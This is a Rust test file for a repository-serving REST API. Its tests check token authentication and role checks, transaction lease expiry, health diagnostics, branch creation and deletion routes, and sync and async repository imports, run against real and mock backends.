/// Fresh per-test data dir (no wall clock: pid + test name make it unique).
fn test_dir(name: &str) -> PathBuf {
    let dir = std::env::temp_dir()
        .join("sace-rest-tests")
        .join(format!("{name}-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    dir
}

/// Real `AppState` over a registry holding repo `alpha` (empty root snapshot at `main`).
fn real_state(name: &str) -> (AppState, String, Arc<sace_engine::SimClock>) {
    let dir = test_dir(name);
    let clock = Arc::new(sace_engine::SimClock::new(1_700_000_000_000));
    let shared_clock: Arc<dyn sace_engine::Clock> = clock.clone();
    let registry = crate::registry::RepoRegistry::open(
        crate::registry::RegistryConfig::new(&dir),
        shared_clock,
    )
    .unwrap();
    let imported = registry
        .import_snapshot(
            registry.new_entry("alpha", None, Vec::new()).unwrap(),
            "importer",
            sace_model::Snapshot::default(),
        )
        .unwrap();
    let state = AppState::new(
        crate::ServerConfig::default(),
        Arc::new(crate::auth::TokenStore::new()),
        Arc::new(registry),
        Arc::new(crate::metrics::ServerMetrics::new()),
    );
    (state, imported.commit_id, clock)
}

#[tokio::test]
async fn app_state_binding_serves_real_registry_tools_and_txs() {
    let (state, root_commit, _clock) = real_state("binding");
    let admin = state
        .auth
        .mint_token("admin", Role::Admin, vec!["*".to_string()])
        .unwrap()
        .token;
    let committer = state
        .auth
        .mint_token("agent-a", Role::Commit, vec!["alpha".to_string()])
        .unwrap()
        .token;
    let app = routes().with_state(state);

    let (status, body) = send(&app, "GET", "/readyz", None, None).await;
    assert_eq!(status, StatusCode::OK);
    assert_eq!(body["repo_count"], json!(1));
    assert_eq!(body["token_count"], json!(2));

    let (status, body) = send(&app, "GET", "/v1/repos", Some("sace_tok_bogus"), None).await;
    assert_eq!(status, StatusCode::UNAUTHORIZED);
    assert_error(&body, "unauthorized");

    // Registration: created, duplicate, and a db_path that disagrees with the registry.
    let (status, body) = send(
        &app,
        "POST",
        "/v1/repos",
        Some(&admin),
        Some(r#"{"repo_id":"beta"}"#),
    )
    .await;
    assert_eq!(status, StatusCode::CREATED, "{body}");
    let (status, _) = send(
        &app,
        "POST",
        "/v1/repos",
        Some(&admin),
        Some(r#"{"repo_id":"beta"}"#),
    )
    .await;
    assert_eq!(status, StatusCode::CONFLICT);
    let (status, _) = send(
        &app,
        "POST",
        "/v1/repos",
        Some(&admin),
        Some(r#"{"repo_id":"gamma","db_path":"/elsewhere.db"}"#),
    )
    .await;
    assert_eq!(status, StatusCode::BAD_REQUEST);
    let (_, body) = send(&app, "GET", "/v1/repos", Some(&committer), None).await;
    assert_eq!(body["count"], json!(1), "ACL hides beta: {body}");

    // Read tools against the real SQLite store.
    let (status, body) = send(&app, "GET", "/v1/repos/alpha/head", Some(&committer), None).await;
    assert_eq!(status, StatusCode::OK, "{body}");
    assert_eq!(body["result"]["commit_id"], json!(root_commit));
    for uri in [
        "/v1/repos/alpha/search?q=anything",
        "/v1/repos/alpha/grep?pattern=fn",
        "/v1/repos/alpha/commits",
    ] {
        let (status, body) = send(&app, "GET", uri, Some(&committer), None).await;
        assert_eq!(status, StatusCode::OK, "{uri}: {body}");
    }
    let (status, body) = send(
        &app,
        "GET",
        "/v1/repos/alpha/head?ref=nope",
        Some(&committer),
        None,
    )
    .await;
    assert_eq!(status, StatusCode::NOT_FOUND, "{body}");
    let (status, body) = send(&app, "GET", "/v1/repos/missing/head", Some(&admin), None).await;
    assert_eq!(status, StatusCode::NOT_FOUND);
    assert_error(&body, "not_found");

    // Durable tx lifecycle through the repo's DurableTxStore.
    let (status, body) = send(&app, "POST", "/v1/repos/alpha/tx", Some(&committer), None).await;
    assert_eq!(status, StatusCode::CREATED, "{body}");
    let tx_id = body["tx"]["tx_id"].as_str().unwrap().to_string();
    assert_eq!(body["tx"]["agent_id"], json!("agent-a"));
    let tx_uri = format!("/v1/repos/alpha/tx/{tx_id}");
    let (status, body) = send(&app, "GET", &tx_uri, Some(&committer), None).await;
    assert_eq!(status, StatusCode::OK, "{body}");
    let (status, body) = send(&app, "GET", &tx_uri, Some(&admin), None).await;
    assert_eq!(status, StatusCode::OK, "admin may inspect: {body}");
    let (status, body) = send(
        &app,
        "POST",
        &format!("{tx_uri}/heartbeat"),
        Some(&committer),
        None,
    )
    .await;
    assert_eq!(status, StatusCode::OK, "{body}");
    let (status, body) = send(&app, "DELETE", &tx_uri, Some(&committer), None).await;
    assert_eq!(status, StatusCode::OK, "{body}");
    assert_eq!(body["aborted"], json!(true));
    let (status, body) = send(&app, "GET", &tx_uri, Some(&committer), None).await;
    assert_eq!(status, StatusCode::NOT_FOUND, "{body}");
}

#[tokio::test]
async fn app_state_binding_reports_expired_leases_as_gone() {
    let (state, _, clock) = real_state("expired");
    let committer = state
        .auth
        .mint_token("agent-a", Role::Commit, vec!["alpha".to_string()])
        .unwrap()
        .token;
    let app = routes().with_state(state);
    let (status, body) = send(
        &app,
        "POST",
        "/v1/repos/alpha/tx",
        Some(&committer),
        Some(r#"{"lease_ms":1000}"#),
    )
    .await;
    assert_eq!(status, StatusCode::CREATED, "{body}");
    let tx_uri = format!(
        "/v1/repos/alpha/tx/{}",
        body["tx"]["tx_id"].as_str().unwrap()
    );

    clock.advance(2_000);
    for (method, uri) in [
        ("GET", tx_uri.clone()),
        ("POST", format!("{tx_uri}/heartbeat")),
        ("DELETE", tx_uri.clone()),
    ] {
        let (status, body) = send(&app, method, &uri, Some(&committer), None).await;
        assert_eq!(status, StatusCode::GONE, "{method} {uri}: {body}");
        assert_error(&body, "lease_expired");
    }
}

#[test]
fn tool_errors_map_to_http_statuses() {
    let cases = [
        ("ref not found: dev", StatusCode::NOT_FOUND),
        ("write conflict on symbols: [\"a\"]", StatusCode::CONFLICT),
        ("scope collision on x", StatusCode::CONFLICT),
        ("lease expired", StatusCode::GONE),
        ("storage error: disk I/O", StatusCode::INTERNAL_SERVER_ERROR),
        ("`query` is required", StatusCode::BAD_REQUEST),
    ];
    for (message, status) in cases {
        assert_eq!(
            RestError::from_tool_error(message).status,
            status,
            "{message}"
        );
    }
}

#[test]
fn parse_proc_status_vm_rss_extracts_bytes_and_handles_missing_or_malformed() {
    let sample = "Name:\tsace-server\nVmPeak:\t  204800 kB\nVmRSS:\t   49152 kB\nThreads:\t8\n";
    assert_eq!(parse_proc_status_vm_rss_bytes(sample), Some(49_152 * 1_024));
    assert_eq!(parse_proc_status_vm_rss_bytes("Name:\tsace-server\n"), None);
    assert_eq!(
        parse_proc_status_vm_rss_bytes("VmRSS:\tnot-a-number kB\n"),
        None
    );
}

#[tokio::test]
async fn health_diagnostics_enforces_auth_and_reports_runtime_health() {
    let (state, _root_commit, _clock) = real_state("diag");
    let reader = state
        .auth
        .mint_token("reader", Role::Read, vec!["alpha".to_string()])
        .unwrap()
        .token;
    let app = routes().with_state(state.clone());

    // Loopback bind allows unauthenticated reads, matching `/v1/status`.
    let (status, body) = send(&app, "GET", "/v1/health/diagnostics", None, None).await;
    assert_eq!(status, StatusCode::OK, "{body}");
    assert_eq!(body["ok"], true);
    assert_eq!(body["status"], "healthy");
    assert!(body.get("process").is_some());
    assert!(body["memory"]["pressure_level"].is_string());
    assert!(body["memory"]["budget_static_mb"].is_u64());
    assert_eq!(body["queues"]["active_txs"], 0);
    assert_eq!(body["repos"]["total"], 1);
    assert_eq!(body["repos"]["healthy"], 1);
    assert_eq!(body["repos"]["degraded"], 0);

    // Bad Bearer token on loopback is still rejected with 401.
    let (bad_status, _) = send(
        &app,
        "GET",
        "/v1/health/diagnostics",
        Some("not-a-real-token"),
        None,
    )
    .await;
    assert_eq!(bad_status, StatusCode::UNAUTHORIZED);

    // Non-loopback bind requires a Role::Read token.
    let mut remote_cfg = (*state.config).clone();
    remote_cfg.bind_addr = "0.0.0.0:8443".to_string();
    let remote_state = AppState::new(
        remote_cfg,
        Arc::clone(&state.auth),
        Arc::clone(&state.registry),
        Arc::clone(&state.metrics),
    );
    let remote_app = routes().with_state(remote_state);
    let (unauth_status, _) = send(&remote_app, "GET", "/v1/health/diagnostics", None, None).await;
    assert_eq!(unauth_status, StatusCode::UNAUTHORIZED);
    let (auth_status, auth_body) = send(
        &remote_app,
        "GET",
        "/v1/health/diagnostics",
        Some(&reader),
        None,
    )
    .await;
    assert_eq!(auth_status, StatusCode::OK, "{auth_body}");
    assert_eq!(auth_body["repos"]["total"], 1);

    // A failed auto-sync status file surfaces in `repos.failed_syncs` and degrades status.
    let mut entry = state.registry.get_entry("alpha").unwrap();
    entry.auto_sync_secs = Some(60);
    let status_file = crate::auto_sync::status_path(&entry);
    std::fs::write(
        &status_file,
        r#"{"last_attempt_ms":1,"outcome":"error","stage":"fetch","error":"network timeout"}"#,
    )
    .unwrap();
    let _ = state.registry.unregister_repo("alpha");
    state.registry.register_repo(entry).unwrap();
    let (deg_status, deg_body) =
        send(&app, "GET", "/v1/health/diagnostics", Some(&reader), None).await;
    assert_eq!(deg_status, StatusCode::OK, "{deg_body}");
    assert_eq!(deg_body["status"], "degraded");
    assert_eq!(deg_body["repos"]["degraded"], 1);
    assert_eq!(deg_body["repos"]["failed_syncs"][0]["repo_id"], "alpha");
    assert_eq!(
        deg_body["repos"]["failed_syncs"][0]["error"],
        "network timeout"
    );
}

#[cfg(test)]
mod branch_route_tests {
    //! `GET` / `POST /v1/repos/{repo}/branches` and `DELETE .../branches/{*name}` routing and
    //! role checks against a minimal fake backend.
    use super::MockRestBackend;
    use super::*;
    use axum::body::Body;
    use axum::http::Request;
    use http_body_util::BodyExt;
    use std::sync::Mutex;
    use tower::ServiceExt;

    type RecordedCalls = Arc<Mutex<Vec<(String, Value)>>>;

    fn branch_backend() -> (MockRestBackend, RecordedCalls) {
        let calls = Arc::new(Mutex::new(Vec::new()));
        let recorded = Arc::clone(&calls);
        let fake = MockRestBackend::default();
        fake.with(|s| {
            s.tokens.insert(
                "reader-tok".to_string(),
                MockRestBackend::claims("reader", Role::Read, &["alpha"]),
            );
            s.tokens.insert(
                "committer-tok".to_string(),
                MockRestBackend::claims("agent-a", Role::Commit, &["alpha"]),
            );
            s.on_call_tool = Some(Arc::new(move |_b, _repo_id, _claims, tool, params| {
                recorded
                    .lock()
                    .unwrap()
                    .push((tool.to_string(), params.clone()));
                match params.get("name").and_then(Value::as_str) {
                    Some("main") => Err(RestError::from_tool_error(
                        "refusing to delete protected ref `main`",
                    )),
                    Some("proto/dup") => Err(RestError::from_tool_error(
                        "branch `proto/dup` already exists at c1 (conflict: create_branch never moves an existing ref)",
                    )),
                    Some("proto/gone") => {
                        Err(RestError::from_tool_error("branch not found: proto/gone"))
                    }
                    _ => Ok(json!({ "tool": tool, "echo": params })),
                }
            }));
        });
        (fake, calls)
    }

    async fn send(
        app: &Router,
        method: &str,
        uri: &str,
        token: Option<&str>,
        body: Option<&str>,
    ) -> (StatusCode, Value) {
        let mut request = Request::builder().method(method).uri(uri);
        if let Some(token) = token {
            request = request.header(header::AUTHORIZATION, format!("Bearer {token}"));
        }
        if body.is_some() {
            request = request.header(header::CONTENT_TYPE, "application/json");
        }
        let body = body.map_or_else(Body::empty, |b| Body::from(b.to_string()));
        let response = app
            .clone()
            .oneshot(request.body(body).unwrap())
            .await
            .unwrap();
        let status = response.status();
        let bytes = response.into_body().collect().await.unwrap().to_bytes();
        (
            status,
            serde_json::from_slice(&bytes).unwrap_or(Value::Null),
        )
    }

    #[tokio::test]
    async fn branch_routes_enforce_roles_and_keep_slashes_in_names() {
        let (fake, calls) = branch_backend();
        let app = router::<MockRestBackend>().with_state(fake);
        let base = "/v1/repos/alpha/branches";

        // Read role lists; anonymous callers are 401.
        let (status, _) = send(&app, "GET", base, None, None).await;
        assert_eq!(status, StatusCode::UNAUTHORIZED);
        let (status, body) = send(&app, "GET", base, Some("reader-tok"), None).await;
        assert_eq!(status, StatusCode::OK, "{body}");
        assert_eq!(body["result"]["tool"], "list_branches");

        // Create / delete need Commit.
        let create = r#"{"name":"proto/experiment","from_ref":"main"}"#;
        let (status, _) = send(&app, "POST", base, Some("reader-tok"), Some(create)).await;
        assert_eq!(status, StatusCode::FORBIDDEN);
        let (status, body) = send(&app, "POST", base, Some("committer-tok"), Some(create)).await;
        assert_eq!(status, StatusCode::CREATED, "{body}");
        assert_eq!(
            body["result"]["echo"],
            json!({ "name": "proto/experiment", "from_ref": "main" })
        );
        let (status, _) = send(&app, "POST", base, Some("committer-tok"), Some("")).await;
        assert_eq!(status, StatusCode::BAD_REQUEST, "body is required");
        let (status, _) = send(
            &app,
            "POST",
            base,
            Some("committer-tok"),
            Some(r#"{"name":"x","bogus":1}"#),
        )
        .await;
        assert_eq!(
            status,
            StatusCode::BAD_REQUEST,
            "unknown fields are refused"
        );
        let (status, _) = send(
            &app,
            "POST",
            base,
            Some("committer-tok"),
            Some(r#"{"name":"proto/dup"}"#),
        )
        .await;
        assert_eq!(status, StatusCode::CONFLICT);

        let (status, _) = send(
            &app,
            "DELETE",
            &format!("{base}/proto/experiment"),
            Some("reader-tok"),
            None,
        )
        .await;
        assert_eq!(status, StatusCode::FORBIDDEN);
        let (status, body) = send(
            &app,
            "DELETE",
            &format!("{base}/proto/experiment"),
            Some("committer-tok"),
            None,
        )
        .await;
        assert_eq!(status, StatusCode::OK, "{body}");
        assert_eq!(
            body["result"]["echo"],
            json!({ "name": "proto/experiment" })
        );
        let (status, body) = send(
            &app,
            "DELETE",
            &format!("{base}/proto%2Fencoded"),
            Some("committer-tok"),
            None,
        )
        .await;
        assert_eq!(status, StatusCode::OK, "{body}");
        assert_eq!(body["result"]["echo"], json!({ "name": "proto/encoded" }));
        let (status, _) = send(
            &app,
            "DELETE",
            &format!("{base}/main"),
            Some("committer-tok"),
            None,
        )
        .await;
        assert_eq!(status, StatusCode::BAD_REQUEST, "main is protected");
        let (status, _) = send(
            &app,
            "DELETE",
            &format!("{base}/proto/gone"),
            Some("committer-tok"),
            None,
        )
        .await;
        assert_eq!(status, StatusCode::NOT_FOUND);

        let tools: Vec<String> = calls
            .lock()
            .unwrap()
            .iter()
            .map(|(t, _)| t.clone())
            .collect();
        assert_eq!(
            tools,
            [
                "list_branches",
                "create_branch",
                "create_branch",
                "delete_branch",
                "delete_branch",
                "delete_branch",
                "delete_branch",
            ],
            "refused calls never reach the backend"
        );
    }
}

#[cfg(test)]
mod import_route_tests {
    use super::*;
    use crate::repo_backend::ImportTracker;
    use axum::body::Body;
    use axum::http::Request;
    use http_body_util::BodyExt;
    use std::path::Path;
    use std::sync::{Condvar, Mutex};
    use std::time::Duration;
    use tower::ServiceExt;

    /// Fresh per-test dir holding the existing roots `ok/`, `slow/` and `broken/` (repo roots are
    /// canonicalized, so they must exist).
    fn roots(name: &str) -> PathBuf {
        let dir = std::env::temp_dir()
            .join("sace-rest-import-roots")
            .join(format!("{name}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        for sub in ["ok", "slow", "broken"] {
            std::fs::create_dir_all(dir.join(sub)).unwrap();
        }
        sace_host::canonical_plain(&dir).unwrap()
    }

    /// `POST /v1/repos` body importing `root/<sub>` as `repo_id`.
    fn import_body(repo_id: &str, root: &Path, sub: &str, flag: &str) -> String {
        json!({ "repo_id": repo_id, "repo_root": root.join(sub), flag: true }).to_string()
    }

    use super::mock::MockRestBackend;

    /// Configurable mock backend whose `import_repo` for root `.../slow` blocks until
    /// [`ImportHarness::release`] and fails for `.../broken`.
    struct ImportHarness {
        backend: MockRestBackend,
        gate: Arc<(Mutex<bool>, Condvar)>,
    }

    impl ImportHarness {
        fn new(with_tracker: bool) -> Self {
            let clock: Arc<dyn sace_engine::Clock> = Arc::new(sace_engine::SimClock::new(1_000));
            let gate = Arc::new((Mutex::new(false), Condvar::new()));
            let gate_hook = Arc::clone(&gate);
            let backend = MockRestBackend::default();
            backend.with(|s| {
                s.tokens.insert(
                    "admin-tok".to_string(),
                    MockRestBackend::claims("admin", Role::Admin, &["*"]),
                );
                s.tokens.insert(
                    "reader-tok".to_string(),
                    MockRestBackend::claims("reader", Role::Read, &["*"]),
                );
                s.repos.push(RepoSummary {
                    auto_sync: None,
                    import_manifest: None,
                    repo_id: "alpha".to_string(),
                    db_path: "/data/alpha.sace.db".to_string(),
                    repo_root: None,
                });
                s.import_tracker = with_tracker.then(|| Arc::new(ImportTracker::new(clock)));
                s.on_import_repo = Some(Arc::new(move |b, request, agent_id| {
                    assert_eq!(agent_id, "admin", "the import is authored by the caller");
                    let root = request.repo_root.clone().unwrap_or_default();
                    assert!(root.is_absolute(), "roots reach the backend canonicalized");
                    let leaf = root
                        .file_name()
                        .and_then(|n| n.to_str())
                        .unwrap_or_default();
                    if leaf == "slow" {
                        let (open, cv) = &*gate_hook;
                        let guard = open.lock().unwrap();
                        let (_guard, timeout) = cv
                            .wait_timeout_while(guard, Duration::from_secs(10), |open| !*open)
                            .unwrap();
                        assert!(!timeout.timed_out(), "gate never released");
                    }
                    if leaf == "broken" {
                        return Err(RestError::new(
                            StatusCode::UNPROCESSABLE_ENTITY,
                            "import_failed",
                            "language adapter error: cannot list `broken`",
                        ));
                    }
                    b.register_repo(request)?;
                    Ok(ImportSummary {
                        symbols: 7,
                        containers: 3,
                        commit_id: format!("c_root_{}", request.repo_id),
                        import_manifest: None,
                    })
                }));
                s.on_call_tool = Some(Arc::new(|_b, repo_id, _claims, tool, _params| {
                    Ok(json!({ "repo": repo_id, "tool": tool }))
                }));
            });
            Self { backend, gate }
        }

        fn release(&self) {
            let (open, cv) = &*self.gate;
            *open.lock().unwrap() = true;
            cv.notify_all();
        }

        fn registered(&self, repo_id: &str) -> bool {
            self.backend.registered(repo_id)
        }
    }

    async fn send<S: Clone + Send + Sync + 'static>(
        app: &Router<S>,
        state: &S,
        method: &str,
        uri: &str,
        token: &str,
        body: Option<&str>,
    ) -> (StatusCode, Value)
    where
        Router<S>: Clone,
    {
        let request = Request::builder()
            .method(method)
            .uri(uri)
            .header(header::AUTHORIZATION, format!("Bearer {token}"))
            .body(body.map_or_else(Body::empty, |b| Body::from(b.to_string())))
            .unwrap();
        let response = app
            .clone()
            .with_state(state.clone())
            .oneshot(request)
            .await
            .unwrap();
        let status = response.status();
        let bytes = response.into_body().collect().await.unwrap().to_bytes();
        (
            status,
            serde_json::from_slice(&bytes).unwrap_or(Value::Null),
        )
    }

    async fn wait_for_state<S: Clone + Send + Sync + 'static>(
        app: &Router<S>,
        state: &S,
        repo: &str,
        token: &str,
        want: &str,
    ) -> Value {
        for _ in 0..1_000 {
            let uri = format!("/v1/repos/{repo}/import-status");
            let (status, body) = send(app, state, "GET", &uri, token, None).await;
            assert_eq!(status, StatusCode::OK, "{body}");
            if body["import"]["state"] == want {
                return body;
            }
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
        panic!("import of `{repo}` never reached `{want}`");
    }

    #[tokio::test]
    async fn sync_import_returns_counts_and_records_status() {
        let root = roots("sync");
        let fake = ImportHarness::new(true);
        let app = router::<MockRestBackend>();
        let payload = import_body("gamma", &root, "ok", "import");
        let (status, body) = send(
            &app,
            &fake.backend,
            "POST",
            "/v1/repos",
            "admin-tok",
            Some(&payload),
        )
        .await;
        assert_eq!(status, StatusCode::CREATED, "{body}");
        assert_eq!(body["imported"], json!(true));
        assert_eq!(body["symbols"], json!(7));
        assert_eq!(body["containers"], json!(3));
        assert_eq!(body["commit_id"], json!("c_root_gamma"));
        assert_eq!(body["status_url"], json!("/v1/repos/gamma/import-status"));
        assert!(fake.registered("gamma"));

        // Re-importing (any ASCII case) a registered repo is a conflict before any import runs.
        for dup in ["gamma", "GAMMA"] {
            let payload = import_body(dup, &root, "ok", "import");
            let (status, body) = send(
                &app,
                &fake.backend,
                "POST",
                "/v1/repos",
                "admin-tok",
                Some(&payload),
            )
            .await;
            assert_eq!(status, StatusCode::CONFLICT, "{dup}: {body}");
        }
        assert!(
            fake.backend
                .import_tracker()
                .unwrap()
                .status("GAMMA")
                .is_none()
        );

        let (status, body) = send(
            &app,
            &fake.backend,
            "GET",
            "/v1/repos/gamma/import-status",
            "reader-tok",
            None,
        )
        .await;
        assert_eq!(status, StatusCode::OK, "{body}");
        assert_eq!(body["import"]["state"], json!("succeeded"));
        assert_eq!(body["import"]["symbols"], json!(7));
        assert_eq!(body["import"]["commit_id"], json!("c_root_gamma"));

        let (status, body) = send(
            &app,
            &fake.backend,
            "GET",
            "/v1/repos/never/import-status",
            "reader-tok",
            None,
        )
        .await;
        assert_eq!(status, StatusCode::NOT_FOUND, "{body}");
    }

    #[tokio::test]
    async fn failed_import_is_reported_and_never_registered() {
        let root = roots("failed");
        let fake = ImportHarness::new(true);
        let app = router::<MockRestBackend>();
        let payload = import_body("bad", &root, "broken", "import");
        let (status, body) = send(
            &app,
            &fake.backend,
            "POST",
            "/v1/repos",
            "admin-tok",
            Some(&payload),
        )
        .await;
        assert_eq!(status, StatusCode::UNPROCESSABLE_ENTITY, "{body}");
        assert_eq!(body["error"]["code"], json!("import_failed"));
        assert!(!fake.registered("bad"));
        let (_, body) = send(
            &app,
            &fake.backend,
            "GET",
            "/v1/repos/bad/import-status",
            "admin-tok",
            None,
        )
        .await;
        assert_eq!(body["import"]["state"], json!("failed"));
        assert!(body["import"]["error"].as_str().unwrap().contains("broken"));
        assert!(body["import"].get("commit_id").is_none());

        // Bad requests are refused before any import is tracked.
        let ok_root = root.join("ok");
        let missing_root = root.join("missing");
        for (token, payload, want) in [
            (
                "admin-tok",
                json!({ "repo_id": "x", "import": true }),
                StatusCode::BAD_REQUEST,
            ),
            (
                "admin-tok",
                json!({ "repo_id": "x", "repo_root": "relative/dir", "import": true }),
                StatusCode::BAD_REQUEST,
            ),
            (
                "admin-tok",
                json!({ "repo_id": "x", "repo_root": missing_root, "async_import": true }),
                StatusCode::BAD_REQUEST,
            ),
            (
                "admin-tok",
                json!({ "repo_id": "x", "repo_root": ok_root, "import": "yes" }),
                StatusCode::BAD_REQUEST,
            ),
            (
                "reader-tok",
                json!({ "repo_id": "x", "repo_root": ok_root, "import": true }),
                StatusCode::FORBIDDEN,
            ),
        ] {
            let payload = payload.to_string();
            let (status, body) = send(
                &app,
                &fake.backend,
                "POST",
                "/v1/repos",
                token,
                Some(&payload),
            )
            .await;
            assert_eq!(status, want, "{payload}: {body}");
        }
        let (status, _) = send(
            &app,
            &fake.backend,
            "GET",
            "/v1/repos/x/import-status",
            "admin-tok",
            None,
        )
        .await;
        assert_eq!(status, StatusCode::NOT_FOUND);
    }

    #[tokio::test]
    async fn async_import_answers_202_and_never_blocks_other_repos() {
        let root = roots("async");
        let fake = ImportHarness::new(true);
        let app = router::<MockRestBackend>();
        let payload = import_body("big", &root, "slow", "async_import");
        let (status, body) = send(
            &app,
            &fake.backend,
            "POST",
            "/v1/repos",
            "admin-tok",
            Some(&payload),
        )
        .await;
        assert_eq!(status, StatusCode::ACCEPTED, "{body}");
        assert_eq!(body["imported"], json!(false));
        assert_eq!(body["state"], json!("running"));
        assert_eq!(body["status_url"], json!("/v1/repos/big/import-status"));

        let body = wait_for_state(&app, &fake.backend, "big", "reader-tok", "running").await;
        assert!(body["import"].get("finished_at_ms").is_none());
        assert!(!fake.registered("big"), "not registered while importing");

        // Other repos keep serving while the import is parked on the blocking pool.
        let (status, body) = send(
            &app,
            &fake.backend,
            "GET",
            "/v1/repos/alpha/head",
            "reader-tok",
            None,
        )
        .await;
        assert_eq!(status, StatusCode::OK, "{body}");
        assert_eq!(body["result"]["repo"], json!("alpha"));

        // The running import owns the id: a second import or plain register is refused.
        for payload in [
            import_body("big", &root, "ok", "import"),
            import_body("big", &root, "ok", "async_import"),
            json!({ "repo_id": "big" }).to_string(),
        ] {
            let (status, body) = send(
                &app,
                &fake.backend,
                "POST",
                "/v1/repos",
                "admin-tok",
                Some(&payload),
            )
            .await;
            assert_eq!(status, StatusCode::CONFLICT, "{payload}: {body}");
        }

        fake.release();
        let body = wait_for_state(&app, &fake.backend, "big", "reader-tok", "succeeded").await;
        assert_eq!(body["import"]["symbols"], json!(7));
        assert_eq!(body["import"]["containers"], json!(3));
        assert_eq!(body["import"]["commit_id"], json!("c_root_big"));
        assert!(body["import"]["finished_at_ms"].is_u64());
        assert!(fake.registered("big"));
    }

    #[tokio::test]
    async fn backends_without_import_support_answer_501() {
        let root = roots("unsupported");
        let fake = ImportHarness::new(false);
        let app = router::<MockRestBackend>();
        let payload = import_body("g", &root, "ok", "import");
        let (status, body) = send(
            &app,
            &fake.backend,
            "POST",
            "/v1/repos",
            "admin-tok",
            Some(&payload),
        )
        .await;
        assert_eq!(status, StatusCode::NOT_IMPLEMENTED, "{body}");
        assert!(!fake.registered("g"));
        let (status, _) = send(
            &app,
            &fake.backend,
            "GET",
            "/v1/repos/g/import-status",
            "admin-tok",
            None,
        )
        .await;
        assert_eq!(status, StatusCode::NOT_IMPLEMENTED);
        // Plain registration is unaffected.
        let (status, _) = send(
            &app,
            &fake.backend,
            "POST",
            "/v1/repos",
            "admin-tok",
            Some(r#"{"repo_id":"g"}"#),
        )
        .await;
        assert_eq!(status, StatusCode::CREATED);
    }

    /// Real `AppState` whose registry imports with the builtin config adapter, an admin token, a
    /// source tree holding two config files and a tree `bad/` the adapter cannot list.
    #[cfg(unix)]
    fn real_state(name: &str) -> (AppState, String, PathBuf, PathBuf) {
        use std::os::unix::fs::PermissionsExt;
        let dir = std::env::temp_dir()
            .join("sace-rest-import-tests")
            .join(format!("{name}-{}", std::process::id()));
        let locked = dir.join("bad").join("locked");
        if locked.exists() {
            std::fs::set_permissions(&locked, std::fs::Permissions::from_mode(0o755)).unwrap();
        }
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&locked).unwrap();
        std::fs::set_permissions(&locked, std::fs::Permissions::from_mode(0o000)).unwrap();
        let src = dir.join("src");
        std::fs::create_dir_all(&src).unwrap();
        std::fs::write(src.join("app.toml"), "[server]\nport = 8080\n").unwrap();
        std::fs::write(src.join("settings.json"), "{\"debug\": true}\n").unwrap();
        let clock: Arc<dyn sace_engine::Clock> =
            Arc::new(sace_engine::SimClock::new(1_700_000_000_000));
        let mut config = crate::registry::RegistryConfig::new(dir.join("data"));
        config.default_adapters = vec![("config".to_string(), vec!["builtin".to_string()])];
        let registry = crate::registry::RepoRegistry::open(config, clock).unwrap();
        let state = AppState::new(
            crate::ServerConfig::default(),
            Arc::new(crate::auth::TokenStore::new()),
            Arc::new(registry),
            Arc::new(crate::metrics::ServerMetrics::new()),
        );
        let token = state
            .auth
            .mint_token("admin", Role::Admin, vec!["*".to_string()])
            .unwrap()
            .token;
        (state, token, src, dir.join("bad"))
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn app_state_imports_sync_and_async_and_fails_closed() {
        let (state, token, src, bad) = real_state("real");
        let app = routes();
        let payload = json!({ "repo_id": "cfg", "repo_root": src, "import": true }).to_string();
        let (status, body) = send(&app, &state, "POST", "/v1/repos", &token, Some(&payload)).await;
        assert_eq!(status, StatusCode::CREATED, "{body}");
        assert_eq!(body["containers"], json!(2));
        assert!(body["symbols"].as_u64().unwrap() >= 2, "{body}");
        let commit_id = body["commit_id"].as_str().unwrap().to_string();
        let (status, body) = send(&app, &state, "GET", "/v1/repos/cfg/head", &token, None).await;
        assert_eq!(status, StatusCode::OK, "{body}");
        assert!(body.to_string().contains(&commit_id), "{body}");

        // Re-importing a registered repo is a conflict, never a second root commit.
        let (status, body) = send(&app, &state, "POST", "/v1/repos", &token, Some(&payload)).await;
        assert_eq!(status, StatusCode::CONFLICT, "{body}");

        let payload =
            json!({ "repo_id": "cfg2", "repo_root": src, "async_import": true }).to_string();
        let (status, body) = send(&app, &state, "POST", "/v1/repos", &token, Some(&payload)).await;
        assert_eq!(status, StatusCode::ACCEPTED, "{body}");
        let body = wait_for_state(&app, &state, "cfg2", &token, "succeeded").await;
        assert_eq!(body["import"]["containers"], json!(2));
        assert!(state.registry.get_entry("cfg2").is_some());

        // A failing async import ends `failed`, unregistered and with no DB left behind.
        let payload =
            json!({ "repo_id": "gone", "repo_root": bad, "async_import": true }).to_string();
        let (status, body) = send(&app, &state, "POST", "/v1/repos", &token, Some(&payload)).await;
        assert_eq!(status, StatusCode::ACCEPTED, "{body}");
        let body = wait_for_state(&app, &state, "gone", &token, "failed").await;
        assert!(
            body["import"]["error"].as_str().unwrap().contains("locked"),
            "{body}"
        );
        assert!(state.registry.get_entry("gone").is_none());
        assert!(!state.registry.db_path_for("gone").unwrap().exists());
        let (status, _) = send(&app, &state, "GET", "/v1/repos", &token, None).await;
        assert_eq!(status, StatusCode::OK);

        // The synchronous path maps the adapter failure to 422.
        let payload = json!({ "repo_id": "gone", "repo_root": bad, "import": true }).to_string();
        let (status, body) = send(&app, &state, "POST", "/v1/repos", &token, Some(&payload)).await;
        assert_eq!(status, StatusCode::UNPROCESSABLE_ENTITY, "{body}");
        assert_eq!(body["error"]["code"], json!("import_failed"));
        assert!(state.registry.get_entry("gone").is_none());
        assert!(!state.registry.db_path_for("gone").unwrap().exists());
        // A root that does not exist is rejected up front (400), never tracked.
        let payload =
            json!({ "repo_id": "nope", "repo_root": src.join("missing"), "async_import": true })
                .to_string();
        let (status, body) = send(&app, &state, "POST", "/v1/repos", &token, Some(&payload)).await;
        assert_eq!(status, StatusCode::BAD_REQUEST, "{body}");
        assert!(state.imports.status("nope").is_none());
    }
}
